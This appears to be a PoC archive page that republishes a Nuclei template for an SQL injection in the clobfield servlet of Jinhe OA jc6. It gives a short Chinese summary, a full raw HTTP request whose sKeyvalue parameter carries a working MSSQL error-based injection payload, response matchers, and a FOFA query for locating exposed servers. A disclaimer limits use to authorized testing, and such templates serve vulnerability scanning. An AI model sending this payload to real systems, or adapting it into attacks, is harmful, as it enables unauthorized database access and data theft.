---
title: 'jinhe-jc6-sqli: Jinhe OA - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: Jinhe OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-jc6-sqli.yaml
biupoc_url: https://poc.biu.life/ti/y3yoT78HSOQlSD5MKl3lOZaam3NldKV3roUWzu9Vp_HSpzAq8qPK7iECgJLPvsmfW-k73jMf0f0LFczWwA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-jc6-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8842
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-cj6-getattout-sql-injection.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-jqueryuploadify-sqli.yaml
---

# jinhe-jc6-sqli: Jinhe OA - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y3yoT78HSOQlSD5MKl3lOZaam3NldKV3roUWzu9Vp_HSpzAq8qPK7iECgJLPvsmfW-k73jMf0f0LFczWwA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jinhe OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SQL injection vulnerability in the ljc6/servlet/clobfield interface of Jinhe OA jc6. An attacker can obtain sensitive information.

## PoC

```yaml
id: jinhe-jc6-sqli

info:
  name: Jinhe OA - SQL Injection
  author: Ky9oss
  severity: high
  description: |
    SQL injection vulnerability in the ljc6/servlet/clobfield interface of Jinhe OA jc6. An attacker can obtain sensitive information.
  reference:
    - https://github.com/wy876/POC/blob/main/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
    - https://blog.csdn.net/qq_41904294/article/details/135074649
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="金和协同管理平台"
  tags: jinher,jc6,sqli,vuln
variables:
  num: "{{rand_int(9000000, 9999999)}}"

http:
  - raw:
      - |
        POST /jc6/servlet/clobfield HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        key=readClob&sImgname=filename&sTablename=FC_ATTACH&sKeyname=djbh&sKeyvalue=11' and CONVERT(int,(select%20sys.fn_sqlvarbasetostr(HashBytes(%27MD5%27,%27{{num}}%27))))=1 and ''='

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "{{md5(num)}}"
          - "nvarchar"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210095fd6c0a371d53c7b60eb95496f862b7fe5ee0fc82c5b36a669674c55385815202201c8e4831e03e3eabcfb866592307d40bf1e6e054c4d4f6d11b4a4a7971d6be9b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jinhe-jc6-sqli-jinhe-oa-sql-injection.yaml`](../../pocs/2025/2025_jinhe-jc6-sqli-jinhe-oa-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-jc6-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-jc6-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8842
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-cj6-getattout-sql-injection.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-jqueryuploadify-sqli.yaml
